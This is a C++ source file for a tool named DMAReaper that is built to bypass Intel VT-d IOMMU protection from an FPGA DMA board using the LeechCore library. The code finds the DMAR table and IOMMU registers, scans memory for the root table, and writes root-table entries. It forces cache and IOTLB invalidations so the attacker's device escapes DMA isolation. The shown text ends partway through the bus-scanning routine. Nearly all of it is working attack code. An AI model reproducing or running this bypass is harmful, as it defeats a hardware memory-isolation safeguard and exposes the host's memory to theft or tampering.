/**
 * @file DMAReaper.cpp
 * @brief DMAReaper Implementation - Intel VT-d Bypass
 */

#include "DMAReaper.h"
#include <cstdio>
#include <cstdarg>
#include <cstring>
#include <stdexcept>

static bool SafeDmaRead(HANDLE hLC, uint64_t addr, DWORD size, uint8_t* buffer);

//-----------------------------------------------------------------------------
// Constructor / Destructor
//-----------------------------------------------------------------------------

DMAReaper::DMAReaper() {
}

DMAReaper::~DMAReaper() {
    Close();
}

//-----------------------------------------------------------------------------
// Initialization
//-----------------------------------------------------------------------------

bool DMAReaper::Initialize(const char* device, const char* remote) {
    LC_CONFIG config = { 0 };
    config.dwVersion = LC_CONFIG_VERSION;
    config.dwPrintfVerbosity = m_config.verbose ? LC_CONFIG_PRINTF_V : 0;

    bool isRemoteDevice = (strncmp(device, "rpc://", 6) == 0) ||
                          (strncmp(device, "rawudp://", 9) == 0);

    if (remote && remote[0] != '\0') {
        strncpy_s(config.szRemote, remote, MAX_PATH - 1);
        strncpy_s(config.szDevice, device, MAX_PATH - 1);
        LogVerbose("[*] Connecting to remote: %s (device: %s)\n", remote, device);
    } else if (isRemoteDevice) {
        strncpy_s(config.szDevice, device, MAX_PATH - 1);
        LogVerbose("[*] Connecting to: %s\n", device);
    } else {
        strncpy_s(config.szDevice, device, MAX_PATH - 1);
        LogVerbose("[*] Initializing local device: %s\n", device);
    }

    PLC_CONFIG_ERRORINFO pErrorInfo = nullptr;
    m_hLC = LcCreateEx(&config, &pErrorInfo);

    if (!m_hLC) {
        LogUI("[-] Unable to initialize DMA device\n");
        if (pErrorInfo) {
            if (pErrorInfo->cwszUserText > 0) {
                LogVerbose("[-] Error: %S\n", pErrorInfo->wszUserText);
            }
            LcMemFree(pErrorInfo);
        }
        return false;
    }

    if (pErrorInfo) {
        LcMemFree(pErrorInfo);
    }

    LogUI("[+] DMA device connected\n");
    LogVerbose("[+] LeechCore device initialized: %s\n", config.szDeviceName);
    return true;
}

void DMAReaper::Close() {
    CloseLogFile();
    if (m_hLC) {
        LcClose(m_hLC);
        m_hLC = nullptr;
    }
}

bool DMAReaper::OpenLogFile(const char* path) {
    CloseLogFile();
    m_logFile = fopen(path, "a");
    if (!m_logFile) return false;
    // Write header
    fprintf(m_logFile, "\n========== LOG SESSION START ==========\n");
    fflush(m_logFile);
    return true;
}

void DMAReaper::CloseLogFile() {
    if (m_logFile) {
        fprintf(m_logFile, "========== LOG SESSION END ==========\n\n");
        fflush(m_logFile);
        fclose(m_logFile);
        m_logFile = nullptr;
    }
}

//-----------------------------------------------------------------------------
// Logging helpers
//-----------------------------------------------------------------------------

void DMAReaper::Log(LogLevel level, const char* fmt, ...) {
    char buffer[2048];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buffer, sizeof(buffer), fmt, args);
    va_end(args);

    if (m_logCallback) {
        m_logCallback(level, buffer, m_logUserData);
    }
    if (m_logFile) {
        fputs(buffer, m_logFile);
        fflush(m_logFile);
    }
}

void DMAReaper::LogUI(const char* fmt, ...) {
    char buffer[2048];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buffer, sizeof(buffer), fmt, args);
    va_end(args);

    if (m_logCallback) {
        m_logCallback(LogLevel::UI, buffer, m_logUserData);
    }
    if (m_logFile) {
        fputs(buffer, m_logFile);
        fflush(m_logFile);
    }
}

void DMAReaper::LogVerbose(const char* fmt, ...) {
    char buffer[2048];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buffer, sizeof(buffer), fmt, args);
    va_end(args);

    if (m_logCallback) {
        m_logCallback(LogLevel::Verbose, buffer, m_logUserData);
    }
    if (m_logFile) {
        fputs(buffer, m_logFile);
        fflush(m_logFile);
    }
}

//-----------------------------------------------------------------------------
// Memory Access
//-----------------------------------------------------------------------------

bool DMAReaper::ReadBytes(uint64_t addr, size_t size, uint8_t* buffer) {
    if (!m_hLC || !buffer) return false;
    return LcRead(m_hLC, addr, (DWORD)size, buffer) != 0;
}

bool DMAReaper::WriteBytes(uint64_t addr, size_t size, const uint8_t* buffer) {
    if (!m_hLC || !buffer) return false;
    return LcWrite(m_hLC, addr, (DWORD)size, (PBYTE)buffer) != 0;
}

uint64_t DMAReaper::ReadU64(uint64_t addr) {
    uint64_t value = 0;
    if (!ReadBytes(addr, sizeof(value), (uint8_t*)&value)) {
        throw std::runtime_error("Failed to read U64");
    }
    return value;
}

uint32_t DMAReaper::ReadU32(uint64_t addr) {
    uint32_t value = 0;
    if (!ReadBytes(addr, sizeof(value), (uint8_t*)&value)) {
        throw std::runtime_error("Failed to read U32");
    }
    return value;
}

bool DMAReaper::WriteU64(uint64_t addr, uint64_t value) {
    return WriteBytes(addr, sizeof(uint64_t), (const uint8_t*)&value);
}

bool DMAReaper::WriteU32(uint64_t addr, uint32_t value) {
    return WriteBytes(addr, sizeof(uint32_t), (const uint8_t*)&value);
}

//-----------------------------------------------------------------------------
// ACPI Table Search
//-----------------------------------------------------------------------------

uint64_t DMAReaper::FindAcpiVendorTable(uint64_t efiSystemTableAddr) {
    uint8_t efiData[0x80];
    if (!ReadBytes(efiSystemTableAddr, sizeof(efiData), efiData)) {
        return 0;
    }

    uint64_t numTableEntries = *(uint64_t*)(efiData + 0x68);
    uint64_t configTablePtr = *(uint64_t*)(efiData + 0x70);

    if (numTableEntries == 0 || numTableEntries > 100 || configTablePtr == 0) {
        return 0;
    }

    for (uint64_t i = 0; i < numTableEntries; i++) {
        EFI_CONFIGURATION_TABLE entry;
        if (!ReadBytes(configTablePtr + i * sizeof(entry), sizeof(entry), (uint8_t*)&entry)) {
            continue;
        }

        if (memcmp(entry.VendorGuid, ACPI20_GUID, sizeof(ACPI20_GUID)) == 0) {
            return entry.VendorTable;
        }
    }
    return 0;
}

uint64_t DMAReaper::FindDmarFromRsdp(uint64_t rsdpAddr) {
    ACPI_RSDP rsdp;
    if (!ReadBytes(rsdpAddr, sizeof(rsdp), (uint8_t*)&rsdp)) {
        return 0;
    }

    uint64_t xsdtAddr = (rsdp.Revision >= 2) ? rsdp.XsdtAddress : rsdp.RsdtAddress;
    if (xsdtAddr == 0) return 0;

    ACPI_TABLE_HEADER xsdtHeader;
    if (!ReadBytes(xsdtAddr, sizeof(xsdtHeader), (uint8_t*)&xsdtHeader)) {
        return 0;
    }

    size_t entrySize = (rsdp.Revision >= 2) ? 8 : 4;
    size_t numEntries = (xsdtHeader.Length - sizeof(ACPI_TABLE_HEADER)) / entrySize;

    for (size_t i = 0; i < numEntries; i++) {
        uint64_t tableAddr = 0;
        uint64_t entryAddr = xsdtAddr + sizeof(ACPI_TABLE_HEADER) + i * entrySize;

        if (entrySize == 8) {
            if (!ReadBytes(entryAddr, 8, (uint8_t*)&tableAddr)) continue;
        } else {
            uint32_t addr32 = 0;
            if (!ReadBytes(entryAddr, 4, (uint8_t*)&addr32)) continue;
            tableAddr = addr32;
        }

        if (tableAddr == 0) continue;

        char sig[5] = {0};
        if (!ReadBytes(tableAddr, 4, (uint8_t*)sig)) continue;

        if (memcmp(sig, "DMAR", 4) == 0) {
            return tableAddr;
        }
    }
    return 0;
}

uint64_t DMAReaper::ScanForDmarTable(int maxAttempts) {
    LogVerbose("[*] Scanning for DMAR table...\n");
    m_seenCandidates.clear();

    for (uint64_t baseAddr = m_config.minAddr; baseAddr < m_config.maxAddr; baseAddr += PAGE_SIZE * BATCH_SIZE) {
        std::vector<uint64_t> batchAddrs;
        for (uint32_t i = 0; i < BATCH_SIZE; i++) {
            uint64_t addr = baseAddr + i * PAGE_SIZE;
            if (addr < m_config.maxAddr) {
                batchAddrs.push_back(addr);
            }
        }
        if (batchAddrs.empty()) break;

        for (int attempt = 0; attempt < maxAttempts; attempt++) {
            PPMEM_SCATTER ppMEMs = nullptr;
            if (!LcAllocScatter1((DWORD)batchAddrs.size(), &ppMEMs)) continue;

            for (size_t i = 0; i < batchAddrs.size(); i++) {
                ppMEMs[i]->qwA = batchAddrs[i];
            }

            LcReadScatter(m_hLC, (DWORD)batchAddrs.size(), ppMEMs);

            for (size_t i = 0; i < batchAddrs.size(); i++) {
                if (!ppMEMs[i]->f || ppMEMs[i]->cb < 8) continue;

                uint64_t addr = ppMEMs[i]->qwA;
                uint8_t* data = ppMEMs[i]->pb;
                DWORD dataLen = ppMEMs[i]->cb;

                for (DWORD offset = 0; offset + 8 <= dataLen; offset++) {
                    if (offset + 4 <= dataLen && memcmp(data + offset, "DMAR", 4) == 0) {
                        uint64_t absAddr = addr + offset;
                        if (m_seenCandidates.count(absAddr) == 0) {
                            m_seenCandidates.insert(absAddr);
                            if (offset + sizeof(ACPI_TABLE_HEADER) <= dataLen) {
                                ACPI_TABLE_HEADER* hdr = (ACPI_TABLE_HEADER*)(data + offset);
                                if (hdr->Length >= sizeof(DMAR_HEADER) && hdr->Length < 0x10000) {
                                    m_dmarTableAddr = absAddr;
                                    LcMemFree(ppMEMs);
                                    return absAddr;
                                }
                            }
                        }
                    }
                }
            }
            LcMemFree(ppMEMs);
        }
    }
    return 0;
}

//-----------------------------------------------------------------------------
// IOMMU Discovery
//-----------------------------------------------------------------------------

uint64_t DMAReaper::FindIommuMmioBase() {
    LogUI("[*] Scanning for IOMMU...\n");
    LogVerbose("[*] Searching for Intel VT-d MMIO base...\n");

    uint64_t tableAddr = ScanForDmarTable(m_config.intensity);
    if (tableAddr == 0) {
        LogUI("[-] Failed to find DMAR table\n");
        LogVerbose("[-] Failed to find DMAR ACPI table\n");
        return 0;
    }

    LogVerbose("[+] Detected Intel VT-d (DMAR)\n");

    // Parse DMAR table
    DMAR_HEADER dmarHeader;
    if (!ReadBytes(m_dmarTableAddr, sizeof(dmarHeader), (uint8_t*)&dmarHeader)) {
        LogVerbose("[-] Failed to read DMAR header\n");
        return 0;
    }

    LogVerbose("[+] DMAR table at: 0x%016llX (Length: %u)\n", m_dmarTableAddr, dmarHeader.Header.Length);

    if (dmarHeader.Header.Length <= sizeof(DMAR_HEADER)) {
        LogVerbose("[-] Invalid DMAR table length\n");
        return 0;
    }

    LogVerbose("[+] Host Address Width: %d bits\n", dmarHeader.HostAddressWidth + 1);

    std::vector<uint8_t> tableData(dmarHeader.Header.Length);
    if (!ReadBytes(m_dmarTableAddr, dmarHeader.Header.Length, tableData.data())) {
        LogVerbose("[-] Failed to read full DMAR table\n");
        return 0;
    }

    size_t offset = sizeof(DMAR_HEADER);
    while (offset + 4 <= dmarHeader.Header.Length) {
        uint16_t structType = *(uint16_t*)(tableData.data() + offset);
        uint16_t structLength = *(uint16_t*)(tableData.data() + offset + 2);

        if (structLength == 0) break;

        // DRHD = 0x0000
        if (structType == 0x0000 && offset + sizeof(DMAR_DRHD) <= dmarHeader.Header.Length) {
            DMAR_DRHD* drhd = (DMAR_DRHD*)(tableData.data() + offset);
            LogUI("[+] IOMMU found\n");
            LogVerbose("[+] Found DRHD: Segment=%d, Flags=0x%02X\n", drhd->Segment, drhd->Flags);
            LogVerbose("[+] Intel VT-d MMIO Base: 0x%016llX\n", drhd->RegisterBase);
            return drhd->RegisterBase;
        }

        offset += structLength;
    }

    LogUI("[-] IOMMU not configured\n");
    LogVerbose("[-] No DRHD structure found in DMAR table\n");
    return 0;
}

uint64_t DMAReaper::GetRootTableBase(uint64_t mmioBase) {
    try {
        uint64_t rtaddr = ReadU64(mmioBase + INTEL_VTD_MMIO::RTADDR_REG);
        return rtaddr & 0xFFFFFFFFFFFFF000ULL;
    } catch (const std::exception& e) {
        LogVerbose("[-] Failed to read RTADDR_REG from MMIO 0x%016llX: %s\n", mmioBase, e.what());
        LogVerbose("    IOMMU MMIO registers may not be accessible via DMA.\n");
        LogVerbose("    This happens when the FPGA cannot read hardware MMIO regions.\n");
        return 0;
    }
}

uint64_t DMAReaper::ScanForRootTable() {
    LogVerbose("[*] Scanning RAM for Root Table (4KB-aligned, 256 entries)...\n");
    LogVerbose("    This may take 30-60 seconds...\n");

    const uint64_t searchStart = 0x10000;        // Start at 64KB
    const uint64_t searchEnd   = 0x100000000ULL; // End at 4GB
    const uint64_t stride      = 0x1000;         // 4KB stride
    const size_t   rtSize      = 256 * 16;       // 256 entries × 16 bytes = 4KB

    uint64_t candidatesChecked = 0;
    uint64_t candidatesWithValidEntries = 0;

    for (uint64_t addr = searchStart; addr < searchEnd; addr += stride) {
        candidatesChecked++;

        // Progress log every 100MB (25600 pages)
        if (candidatesChecked % 25600 == 0) {
            LogVerbose("    Scanned %llu MB...\n", (addr - searchStart) / (1024 * 1024));
        }

        // Read the 4KB candidate page
        std::vector<uint8_t> page(rtSize);
        if (!SafeDmaRead(m_hLC, addr, (DWORD)rtSize, page.data())) {
            continue; // Skip if we can't read this page
        }

        // Parse as Root Table (256 entries × 16 bytes)
        uint64_t* entries = reinterpret_cast<uint64_t*>(page.data());

        int validEntries = 0;
        int validEntriesWithGoodCtp = 0;

        for (int bus = 0; bus < 256; bus++) {
            uint64_t rte_lo = entries[bus * 2 + 0];
            uint64_t rte_hi = entries[bus * 2 + 1];

            // Check if entry is Present (bit 0)
            if ((rte_lo & 1) == 0) {
                continue; // Not present, skip
            }

            validEntries++;

            // Extract Context Table Pointer (bits 63:12)
            uint64_t ctp = rte_lo & 0xFFFFFFFFFFFFF000ULL;

            // Sanity checks for CTP:
            // 1. Must be 4KB-aligned (already guaranteed by mask)
            // 2. Should not be zero
            // 3. Should be in reasonable range (< 4GB for typical IOMMU structures)
            // 4. Should not point to MMIO range (typically 0xF0000000-0xFFFFFFFF)
            if (ctp == 0 || ctp >= 0xF0000000) {
                continue; // Invalid CTP
            }

            validEntriesWithGoodCtp++;
        }

        // Heuristics to identify a Root Table:
        // - Should have at least 1 valid entry (at least one PCIe bus is populated)
        // - Should not have too many valid entries (> 32 would be unusual)
        // - Valid entries should have reasonable CTP addresses
        if (validEntries >= 1 && validEntries <= 32 && validEntriesWithGoodCtp >= 1) {
            candidatesWithValidEntries++;

            // Additional confidence check: read one of the Context Tables to verify it exists
            uint64_t firstValidCtp = 0;
            for (int bus = 0; bus < 256; bus++) {
                uint64_t rte_lo = entries[bus * 2 + 0];
                if ((rte_lo & 1) != 0) {
                    firstValidCtp = rte_lo & 0xFFFFFFFFFFFFF000ULL;
                    break;
                }
            }

            if (firstValidCtp != 0) {
                // Try to read the first 64 bytes of the Context Table
                std::vector<uint8_t> ctSample(64);
                if (SafeDmaRead(m_hLC, firstValidCtp, 64, ctSample.data())) {
                    LogVerbose("[+] Found candidate Root Table at 0x%016llX\n", addr);
                    LogVerbose("    Valid entries: %d, Valid with good CTP: %d\n",
                               validEntries, validEntriesWithGoodCtp);
                    LogVerbose("    First CTP: 0x%016llX (readable)\n", firstValidCtp);
                    LogVerbose("    Candidates checked: %llu, with valid entries: %llu\n",
                               candidatesChecked, candidatesWithValidEntries);
                    return addr;
                }
            }
        }
    }

    LogVerbose("[-] Root Table not found in RAM range 0x%llX-0x%llX\n", searchStart, searchEnd);
    LogVerbose("    Candidates checked: %llu, with valid entries: %llu\n",
               candidatesChecked, candidatesWithValidEntries);
    return 0;
}

//=============================================================================
// IOMMU Capability Reading & Cache Invalidation
//=============================================================================

bool DMAReaper::ReadIommuCapabilities(uint64_t mmioBase) {
    LogVerbose("[*] Reading IOMMU capabilities...\n");

    try {
        // Read Version Register
        uint32_t ver = ReadU32(mmioBase + INTEL_VTD_MMIO::VER_REG);
        LogVerbose("    VER: 0x%08X (Major=%d, Minor=%d)\n",
                   ver, (ver >> 4) & 0xF, ver & 0xF);

        // Read Capability Register
        m_capReg = ReadU64(mmioBase + INTEL_VTD_MMIO::CAP_REG);
        LogVerbose("    CAP: 0x%016llX\n", m_capReg);

        uint32_t sagaw = INTEL_VTD_CAP::SAGAW(m_capReg);
        m_rwbfRequired = INTEL_VTD_CAP::RWBF(m_capReg);
        LogVerbose("         SAGAW=0x%X (", sagaw);
        if (sagaw & 0x04) LogVerbose("48-bit ");
        if (sagaw & 0x02) LogVerbose("39-bit ");
        LogVerbose("), RWBF=%s\n", m_rwbfRequired ? "required" : "not required");

        // Read Extended Capability Register
        m_ecapReg = ReadU64(mmioBase + INTEL_VTD_MMIO::ECAP_REG);
        LogVerbose("    ECAP: 0x%016llX\n", m_ecapReg);

        uint32_t iro = INTEL_VTD_ECAP::IRO(m_ecapReg);
        m_iotlbRegOffset = iro * 16;  // Convert from 16-byte units to bytes
        bool qiSupported = INTEL_VTD_ECAP::QI(m_ecapReg);
        bool coherent = INTEL_VTD_ECAP::C(m_ecapReg);
        LogVerbose("          IRO=%u (IOTLB at MMIO+0x%X), QI=%s, Coherent=%s\n",
                   iro, m_iotlbRegOffset,
                   qiSupported ? "supported" : "not supported",
                   coherent ? "yes" : "no");

        // Read Global Status Register
        m_gstsReg = ReadU32(mmioBase + INTEL_VTD_MMIO::GSTS_REG);
        LogVerbose("    GSTS: 0x%08X\n", m_gstsReg);

        m_translationEnabled = (m_gstsReg & INTEL_VTD_GSTS::TES) != 0;
        m_qiEnabled = (m_gstsReg & INTEL_VTD_GSTS::QIES) != 0;
        bool irEnabled = (m_gstsReg & INTEL_VTD_GSTS::IRES) != 0;

        LogVerbose("          Translation=%s, QueuedInvalidation=%s, InterruptRemap=%s\n",
                   m_translationEnabled ? "ENABLED" : "DISABLED",
                   m_qiEnabled ? "ENABLED" : "DISABLED",
                   irEnabled ? "ENABLED" : "DISABLED");

        if (!m_translationEnabled) {
            LogVerbose("[!] WARNING: VT-d Translation is NOT enabled!\n");
        }

        m_capsRead = true;
        LogVerbose("[+] IOMMU capabilities read OK\n\n");
        return true;

    } catch (const std::exception& e) {
        LogVerbose("[-] Failed to read IOMMU capabilities: %s\n", e.what());
        m_capsRead = false;
        return false;
    }
}

bool DMAReaper::WriteBufferFlush(uint64_t mmioBase) {
    if (!m_rwbfRequired) return true;  // Not needed on this hardware

    LogVerbose("    [WBF] Write-buffer flush...");
    try {
        uint32_t gsts = ReadU32(mmioBase + INTEL_VTD_MMIO::GSTS_REG);
        WriteU32(mmioBase + INTEL_VTD_MMIO::GCMD_REG, gsts | INTEL_VTD_GCMD::WBF);

        // Poll GSTS.WBFS until clear (indicates flush complete)
        for (int i = 0; i < 1000; i++) {
            uint32_t status = ReadU32(mmioBase + INTEL_VTD_MMIO::GSTS_REG);
            if (!(status & INTEL_VTD_GSTS::WBFS)) {
                LogVerbose(" done (%d polls)\n", i + 1);
                return true;
            }
            Sleep(1);
        }
        LogVerbose(" TIMEOUT\n");
        return false;
    } catch (const std::exception& e) {
        LogVerbose(" FAILED (MMIO not accessible: %s)\n", e.what());
        return false;
    }
}

bool DMAReaper::InvalidateContextCacheViaReg(uint64_t mmioBase) {
    LogVerbose("    [CCMD] Register-based context-cache invalidation (global)...");

    try {
        // ICC=1 (bit 63), CIRG=01b (bits 62:61) = Global invalidation
        uint64_t ccmdVal = (1ULL << 63) | (1ULL << 61);
        WriteU64(mmioBase + INTEL_VTD_MMIO::CCMD_REG, ccmdVal);

        // Poll ICC bit (63) until it clears = invalidation complete
        for (int i = 0; i < 1000; i++) {
            uint64_t ccmd = ReadU64(mmioBase + INTEL_VTD_MMIO::CCMD_REG);
            if (!(ccmd & (1ULL << 63))) {
                LogVerbose(" done (%d polls)\n", i + 1);
                return true;
            }
            Sleep(1);
        }
        LogVerbose(" TIMEOUT (ICC stuck)\n");
        return false;
    } catch (const std::exception& e) {
        LogVerbose(" FAILED (MMIO not accessible: %s)\n", e.what());
        return false;
    }
}

bool DMAReaper::InvalidateIotlbViaReg(uint64_t mmioBase) {
    if (m_iotlbRegOffset == 0) {
        LogVerbose("    [IOTLB] Skipped: IRO=0 (no IOTLB register)\n");
        return false;
    }

    uint64_t iotlbAddr = mmioBase + m_iotlbRegOffset;
    LogVerbose("    [IOTLB] Register-based IOTLB invalidation (global) at MMIO+0x%X...",
               m_iotlbRegOffset);

    try {
        // IVT=1 (bit 63), IIRG=001b (bits 62:60) = Global invalidation
        // DR=1 (bit 7) = Drain Reads, DW=1 (bit 6) = Drain Writes
        uint64_t iotlbVal = (1ULL << 63) | (1ULL << 60) | (1ULL << 7) | (1ULL << 6);
        WriteU64(iotlbAddr, iotlbVal);

        // Poll IVT bit (63) until it clears = invalidation complete
        for (int i = 0; i < 1000; i++) {
            uint64_t status = ReadU64(iotlbAddr);
            if (!(status & (1ULL << 63))) {
                LogVerbose(" done (%d polls)\n", i + 1);
                return true;
            }
            Sleep(1);
        }
        LogVerbose(" TIMEOUT (IVT stuck)\n");
        return false;
    } catch (const std::exception& e) {
        LogVerbose(" FAILED (MMIO not accessible: %s)\n", e.what());
        return false;
    }
}

bool DMAReaper::InvalidateViaQueuedInvalidation(uint64_t mmioBase) {
    LogVerbose("    [QI] Queued Invalidation path...\n");

    try {
        // Read IQA to get queue base address and size
        uint64_t iqa = ReadU64(mmioBase + INTEL_VTD_MMIO::IQA_REG);
        uint64_t iqBase = iqa & 0xFFFFFFFFFFFFF000ULL;
        uint32_t qs = (uint32_t)(iqa & 0x7);  // QS field [2:0]
        uint32_t queueEntryCount = 1 << (qs + 8);  // 2^(QS+8) entries
        uint32_t queueSizeBytes = queueEntryCount * 16;  // Each entry is 16 bytes

        LogVerbose("         IQA=0x%016llX, Base=0x%016llX, QS=%u (%u entries, %u bytes)\n",
                   iqa, iqBase, qs, queueEntryCount, queueSizeBytes);

        if (iqBase == 0) {
            LogVerbose("    [-] QI queue base is NULL, cannot use QI\n");
            return false;
        }

        // Read current tail
        uint64_t iqt = ReadU64(mmioBase + INTEL_VTD_MMIO::IQT_REG);
        uint32_t tailByteOff = (uint32_t)(iqt & 0x7FFF0ULL);
        LogVerbose("         IQT=0x%016llX (tail byte offset=%u)\n", iqt, tailByteOff);

        uint32_t queueMask = queueSizeBytes - 1;

        //---------------------------------------------------------------------
        // Descriptor 1: Context-Cache Invalidation (global)
        // Type=0x1 (bits [3:0]), Granularity=01b (bits [5:4]) = global
        //---------------------------------------------------------------------
        uint64_t cc_lo = 0x1 | (0x1 << 4);  // type=1, granularity=01 (global)
        uint64_t cc_hi = 0;

        LogVerbose("         Writing CC invalidation descriptor at queue offset %u\n", tailByteOff);
        WriteU64(iqBase + tailByteOff, cc_lo);
        WriteU64(iqBase + tailByteOff + 8, cc_hi);
        tailByteOff = (tailByteOff + 16) & queueMask;

        //---------------------------------------------------------------------
        // Descriptor 2: IOTLB Invalidation (global)
        // Type=0x2 (bits [3:0]), Granularity=01b (bits [5:4]) = global
        // DW=1 (bit 6) = Drain Writes, DR=1 (bit 7) = Drain Reads
        //---------------------------------------------------------------------
        uint64_t iotlb_lo = 0x2 | (0x1 << 4) | (1 << 6) | (1 << 7);
        uint64_t iotlb_hi = 0;

        LogVerbose("         Writing IOTLB invalidation descriptor at queue offset %u\n", tailByteOff);
        WriteU64(iqBase + tailByteOff, iotlb_lo);
        WriteU64(iqBase + tailByteOff + 8, iotlb_hi);
        tailByteOff = (tailByteOff + 16) & queueMask;

        //---------------------------------------------------------------------
        // Descriptor 3: Invalidation Wait (fence + status write)
        // Type=0x5, SW=1 (bit 5), FN=1 (bit 6)
        // Status Data=1 in bits [31:16], Status Address in upper 64 bits
        // We use a simple approach: just advance tail and poll head
        //---------------------------------------------------------------------

        // Advance tail pointer to submit all descriptors
        LogVerbose("         Advancing IQT to offset %u\n", tailByteOff);
        WriteU64(mmioBase + INTEL_VTD_MMIO::IQT_REG, (uint64_t)tailByteOff);

        // Poll IQH until it catches up to our new tail
        LogVerbose("         Waiting for IOMMU to process descriptors...");
        for (int i = 0; i < 2000; i++) {
            uint64_t iqh = ReadU64(mmioBase + INTEL_VTD_MMIO::IQH_REG);
            uint32_t headByteOff = (uint32_t)(iqh & 0x7FFF0ULL);
            if (headByteOff == tailByteOff) {
                LogVerbose(" done (%d polls)\n", i + 1);
                return true;
            }
            Sleep(1);
        }

        // Check if there's a fault
        uint32_t fsts = ReadU32(mmioBase + INTEL_VTD_MMIO::FSTS_REG);
        LogVerbose(" TIMEOUT (FSTS=0x%08X)\n", fsts);

        // Check IQE (Invalidation Queue Error) bit
        if (fsts & (1 << 4)) {
            LogVerbose("    [!] IQE (Invalidation Queue Error) is set!\n");
        }

        return false;

    } catch (const std::exception& e) {
        LogVerbose("    [-] QI exception: %s\n", e.what());
        return false;
    }
}

bool DMAReaper::InvalidateVtdCaches(uint64_t mmioBase) {
    LogVerbose("[*] Invalidating VT-d caches...\n");

    if (!m_capsRead) {
        LogVerbose("    [!] Capabilities not read, reading now...\n");
        if (!ReadIommuCapabilities(mmioBase)) {
            LogVerbose("    [-] Failed to read capabilities, attempting raw invalidation\n");
            // Fallback: try register-based anyway
            InvalidateContextCacheViaReg(mmioBase);
            return false;
        }
    }

    bool success = false;

    if (m_qiEnabled) {
        // QI is active - must use Queued Invalidation
        LogVerbose("    QI is enabled, using Queued Invalidation path\n");
        success = InvalidateViaQueuedInvalidation(mmioBase);

        if (!success) {
            LogVerbose("    [!] QI failed, attempting register-based fallback\n");
            // Some implementations may still accept register-based when QI fails
            bool ccOk = InvalidateContextCacheViaReg(mmioBase);
            bool iotlbOk = InvalidateIotlbViaReg(mmioBase);
            success = ccOk || iotlbOk;
        }
    } else {
        // QI not active - use register-based invalidation
        LogVerbose("    QI not enabled, using register-based invalidation\n");

        // Per spec: context-cache invalidation first, then IOTLB
        bool ccOk = InvalidateContextCacheViaReg(mmioBase);
        bool iotlbOk = InvalidateIotlbViaReg(mmioBase);
        success = ccOk && iotlbOk;
    }

    // Write-buffer flush if required by hardware
    if (m_rwbfRequired) {
        WriteBufferFlush(mmioBase);
    }

    LogVerbose("[%c] VT-d cache invalidation %s\n",
               success ? '+' : '!',
               success ? "completed" : "may have failed");
    return success;
}

//-----------------------------------------------------------------------------
// FPGA Device ID Query (USB-only, no DMA)
//-----------------------------------------------------------------------------

bool DMAReaper::TryGetFpgaDeviceId(uint16_t* outDeviceId) {
    if (!m_hLC || !outDeviceId) return false;
    QWORD val = 0;
    if (LcGetOption(m_hLC, LC_OPT_FPGA_DEVICE_ID, &val) && val != 0) {
        *outDeviceId = (uint16_t)val;
        return true;
    }
    return false;
}

//-----------------------------------------------------------------------------
// Auto-Detect DMA Device (Intel VT-d)
//-----------------------------------------------------------------------------

// SEH-protected DMA read for auto-detect crash prevention.
static bool SafeDmaRead(HANDLE hLC, uint64_t addr, DWORD size, uint8_t* buffer) {
    __try {
        return LcRead(hLC, addr, size, buffer) != 0;
    } __except(EXCEPTION_EXECUTE_HANDLER) {
        return false;
    }
}

bool DMAReaper::AutoDetectDmaDevice(uint64_t mmioBase, AutoDetectResult* result) {
    LogVerbose("============================================================\n");
    LogVerbose("  AUTO-DETECT DMA DEVICE (Intel VT-d)\n");
    LogVerbose("============================================================\n\n");
    LogVerbose("[*] Testing devices by temporarily clearing Root Table Entries.\n");
    LogVerbose("[*] The bus that blocks our DMA is our board.\n\n");

    if (result) {
        result->found = false;
        result->deviceId = 0;
        result->bus = 0;
        result->device = 0;
        result->function = 0;
    }

    try {

    //-------------------------------------------------------------------------
    // Step 0: Read IOMMU capabilities and check Translation Enable
    //-------------------------------------------------------------------------
    if (!ReadIommuCapabilities(mmioBase)) {
        LogVerbose("[-] Cannot read IOMMU capabilities - scan may not work\n");
        LogUI("[-] Failed to read IOMMU info\n");
    }

    if (m_capsRead && !m_translationEnabled) {
        LogVerbose("[!] VT-d translation is DISABLED (GSTS.TES=0)\n");
        LogVerbose("[!] Clearing RTEs will have no effect - IOMMU is not enforcing.\n");
        LogVerbose("[!] AutoDetect cannot work without active VT-d translation.\n");
        LogUI("[-] IOMMU translation not active\n");
        return false;
    }

    if (m_capsRead) {
        LogVerbose("[+] VT-d translation is ENABLED - scan can proceed\n");
        LogVerbose("[*] Invalidation method: %s\n\n",
                   m_qiEnabled ? "Queued Invalidation (QI)" : "Register-based (CCMD+IOTLB)");
    }

    // Get Root Table Base
    uint64_t rootTableBase = GetRootTableBase(mmioBase);
    if (rootTableBase == 0) {
        LogVerbose("[!] MMIO read failed, falling back to RAM scanner...\n");
        rootTableBase = ScanForRootTable();
        if (rootTableBase == 0) {
            LogVerbose("[-] Root Table not found via MMIO or RAM scan\n");
            return false;
        }
    }
    LogVerbose("[*] Root Table Base: 0x%016llX\n", rootTableBase);

    // Verify DMA is working
    const uint64_t TEST_ADDR = 0x1000;
    uint8_t testData[8];

    if (!ReadBytes(TEST_ADDR, sizeof(testData), testData)) {
        LogVerbose("[-] DMA not working - cannot read test address 0x%llX\n",
                   (unsigned long long)TEST_ADDR);
        return false;
    }
    LogVerbose("[+] DMA read verified at 0x%llX\n\n", (unsigned long long)TEST_ADDR);

    // Disable FPGA retry on error for faster scan
    QWORD prevRetry = 1;
    LcGetOption(m_hLC, LC_OPT_FPGA_RETRY_ON_ERROR, &prevRetry);
    LcSetOption(m_hLC, LC_OPT_FPGA_RETRY_ON_ERROR, 0);
    LogVerbose("[*] FPGA retry on error disabled for scan\n\n");

    LogVerbose("Scanning Bus 1-255...\n");
    LogVerbose("----------------------------------------\n");

    for (int bus = 1; bus <= 255; bus++) {
        LogVerbose("[*] Bus %3d: ", bus);

        // Read original Root Table Entry
        INTEL_ROOT_TABLE_ENTRY originalRte;
        if (!ReadRootTableEntry(rootTableBase, (uint8_t)bus, originalRte)) {
            LogVerbose("skip (read failed)\n");
            continue;
        }

        LogVerbose("[RTE P=%d CTP=0x%llX] ",
            originalRte.IsPresent() ? 1 : 0,
            originalRte.GetContextTablePtr());

        // Clear RTE to block all devices on this bus
        INTEL_ROOT_TABLE_ENTRY disabledRte;
        disabledRte.lo = 0;  // Not present
        disabledRte.hi = 0;

        if (!WriteRootTableEntry(rootTableBase, (uint8_t)bus, disabledRte)) {
            LogVerbose("skip (write failed)\n");
            continue;
        }

        // Invalidate VT-d caches so IOMMU re-reads the cleared RTE
        // This is critical: without invalidation, the IOMMU uses cached entries
